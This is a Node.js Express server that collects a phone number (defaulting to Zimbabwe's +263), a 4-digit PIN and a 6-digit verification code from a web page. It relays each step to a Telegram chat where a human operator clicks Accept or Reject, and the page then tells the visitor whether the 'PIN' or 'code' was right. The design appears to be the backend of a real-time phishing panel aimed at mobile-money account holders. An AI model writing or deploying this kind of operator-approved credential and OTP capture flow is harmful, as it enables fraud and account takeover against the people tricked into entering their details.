const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

const sessions = new Map();

function normalizePhone(raw) {
  const digits = String(raw || "").replace(/\D/g, "");
  if (digits.length === 10 && digits.startsWith("0")) return `+263${digits.slice(1)}`;
  if (digits.length === 9) return `+263${digits}`;
  if (digits.length >= 10 && digits.length <= 15) return `+${digits}`;
  return null;
}

function makeRefCode() {
  return `REF-${Math.random().toString(36).slice(2, 6).toUpperCase()}`;
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) return null;

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });

  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, data);
  }
  return data;
}

async function sendDecisionPrompt(session, stageType, note = "") {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) return;

  const stageLabel =
    stageType === "PIN"
      ? "PIN Submitted (Awaiting Approval)"
      : "Verification Code Submitted (Awaiting Final Approval)";

  const text =
    `🔔 *Verification Request*\n` +
    `Reference: \`${session.refCode}\`\n` +
    `Phone: \`${session.phone}\`\n` +
    `Status: ${stageLabel}` +
    (note ? `\nNote: ${note}` : "");

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `approve:${stageType}:${session.id}` },
          { text: "❌ Reject", callback_data: `reject:${stageType}:${session.id}` }
        ]
      ]
    }
  });
}

// Start or submit Phone + PIN
app.post("/api/submit-pin", async (req, res) => {
  const phone = normalizePhone(req.body.phone);
  const pin = String(req.body.pin || "").trim();

  if (!phone) {
    return res.status(400).json({ error: "Please enter a valid phone number." });
  }
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Please enter a 4-digit PIN." });
  }

  let session = req.body.sessionId ? sessions.get(req.body.sessionId) : null;
  if (!session) {
    const id = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
    session = {
      id,
      refCode: makeRefCode(),
      phone,
      status: "PENDING_PIN"
    };
    sessions.set(id, session);
  } else {
    session.phone = phone;
    session.status = "PENDING_PIN";
  }

  await sendDecisionPrompt(session, "PIN");
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Resend verification code notification
app.post("/api/resend-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }

  session.status = "CODE_READY";
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (chatId) {
    await telegramApi("sendMessage", {
      chat_id: chatId,
      text:
        `🔁 *Verification Code Resent*\n` +
        `Reference: \`${session.refCode}\`\n` +
        `Phone: \`${session.phone}\``,
      parse_mode: "Markdown"
    });
  }

  return res.json({ ok: true, status: session.status });
});

// Submit 6-digit verification code
app.post("/api/submit-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  const code = String(req.body.code || "").trim();

  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }
  if (!/^\d{6}$/.test(code)) {
    return res.status(400).json({ error: "Please enter a 6-digit verification code." });
  }

  session.status = "PENDING_CODE";
  await sendDecisionPrompt(session, "CODE");
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    status: session.status
  });
});

// Poll current session status
app.get("/api/session/:id", (req, res) => {
  const session = sessions.get(req.params.id);
  if (!session) {
    return res.status(404).json({ error: "Session not found." });
  }
  return res.json({
    sessionId: session.id,
    refCode: session.refCode,
    phone: session.phone,
    status: session.status
  });
});

// Telegram button callback webhook
app.post("/api/telegram-webhook", async (req, res) => {
  const cb = req.body && req.body.callback_query;
  if (!cb) return res.sendStatus(200);

  const authorizedChatId = String(process.env.TELEGRAM_CHAT_ID || "");
  if (authorizedChatId && String(cb.message.chat.id) !== authorizedChatId) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized user.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  const [action, stageType, sessionId] = String(cb.data || "").split(":");
  const session = sessions.get(sessionId);

  if (!session) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Session expired or server restarted.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  let statusText = "";
  if (stageType === "PIN") {
    if (action === "approve") {
      session.status = "PIN_APPROVED";
      statusText = "✅ PIN Accepted";
    } else {
      session.status = "WRONG_PIN";
      statusText = "❌ PIN Rejected (Wrong PIN)";
    }
  } else if (stageType === "CODE") {
    if (action === "approve") {
      session.status = "VERIFIED";
      statusText = "✅ Verification Code Accepted (Client notified: <10 mins)";
    } else {
      session.status = "WRONG_CODE";
      statusText = "❌ Code Rejected (Wrong verification code)";
    }
  }

  await telegramApi("answerCallbackQuery", {
    callback_query_id: cb.id,
    text: statusText
  });

  await telegramApi("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text:
      `Reference: \`${session.refCode}\`\n` +
      `Phone: \`${session.phone}\`\n` +
      `Result: *${statusText}*`,
    parse_mode: "Markdown",
    reply_markup: { inline_keyboard: [] }
  });

  return res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  const externalUrl = process.env.RENDER_EXTERNAL_URL;
  if (externalUrl && process.env.TELEGRAM_BOT_TOKEN) {
    await telegramApi("setWebhook", {
      url: `${externalUrl}/api/telegram-webhook`,
      allowed_updates: ["callback_query", "message"]
    });
  }
});
